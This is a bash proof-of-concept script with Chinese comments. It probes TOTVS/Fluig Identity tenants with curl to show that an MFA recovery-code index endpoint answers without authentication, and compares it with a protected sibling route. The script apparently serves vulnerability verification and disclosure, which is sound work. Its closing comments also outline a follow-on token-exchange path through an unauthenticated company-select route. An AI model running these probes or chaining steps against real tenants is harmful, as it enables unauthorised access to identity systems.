#!/usr/bin/env bash
# TOTVS Identity / Fluig Identity —— MFA 恢复码「随机校验下标」接口未授权
# 目标形态: <TENANT>.customerfi.com / <TENANT>.fluigidentity.com（CloudFront 前置，源站 Tomcat on K8s）
# 目的: 证明 GET /api/auth/v1/recovery-codes/generate-random-indexes 漏挂鉴权
#       （同族 /recovery-codes/me 有鉴权前置，作反证）

HOST="https://<TENANT>.customerfi.com"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
COMMON=(-sS --http2 --max-time 20 -H "User-Agent: $UA" -H 'Accept-Language: pt-BR,pt;q=0.9')
# 若本机挂代理，必须加 --noproxy '*'，否则代理页会伪造出 200

echo '=== [0] 边缘基线：不存在的路径应为 404 / 0B ==='
curl "${COMMON[@]}" -o /dev/null -D - "$HOST/zzz-sec-test-iAUTH"
# 期望: HTTP/2 404, content-length: 0

echo; echo '=== [1] 核心：零 Cookie、零 Authorization ==='
curl "${COMMON[@]}" -D - "$HOST/api/auth/v1/recovery-codes/generate-random-indexes"
# 命中判据:
#   HTTP/2 200
#   content-type: application/json
#   content-length: 19
#   body: {"indexes":[i,j,k]}        例如 {"indexes":[1,4,6]}
#   header: x-idm-task-id: <hex>
#   header: x-cache: Miss from cloudfront   （打到源站，非边缘伪造）

echo; echo '=== [2] 反证：同族恢复码本体接口有鉴权 ==='
curl "${COMMON[@]}" -D - "$HOST/api/auth/v1/recovery-codes/me?mfaType=APP"
# 期望: HTTP/2 403, content-length: 45
#       {"code":403,"message":"User not authorized."}
# 与 [1] 同头同会话、一个 200 出业务数据一个 403 被拦 => 单条路由漏挂鉴权

echo; echo '=== [3] 补充：父路径仅 POST，路由确实存在 ==='
curl "${COMMON[@]}" -o - -w '\n%{http_code}\n' "$HOST/api/auth/v1/recovery-codes"
# 期望: 405, {"code":405,"message":"HTTP 405 Method Not Allowed"}

# ---------------------------------------------------------------------------
# 判读要点
#  * 只看状态码会误判：必须同时看 content-type / body 首字符 / x-idm-task-id。
#  * [1] 的 indexes 每次请求随机变化是正常的（服务端每次随机抽 3 个下标）。
#  * 影响边界：返回值只是下标，不含恢复码值，单独不能换会话、不能绕 MFA。
#    它只泄露"服务端下次校验会问恢复码集合的第几位"以及集合长度上限（实测 max=6）。
#
# 同族旁证（同主机，未闭环）：
#   GET /api/auth/v1/companies/select/<任意串>
#     -> 404 {"code":"IDM_OTT_0003","message":"OTT not found.",
#             "detailMessage":"OTT not found for ID: <原样回显输入>"}
#   company-select 路由无鉴权前置，只缺一个有效 OTT；拿到 OTT 后可：
#   POST /api/auth/v1/token  grant_type=http://fluigidentity.com/api/company/select
#        &select_company_token=<OTT>
# ---------------------------------------------------------------------------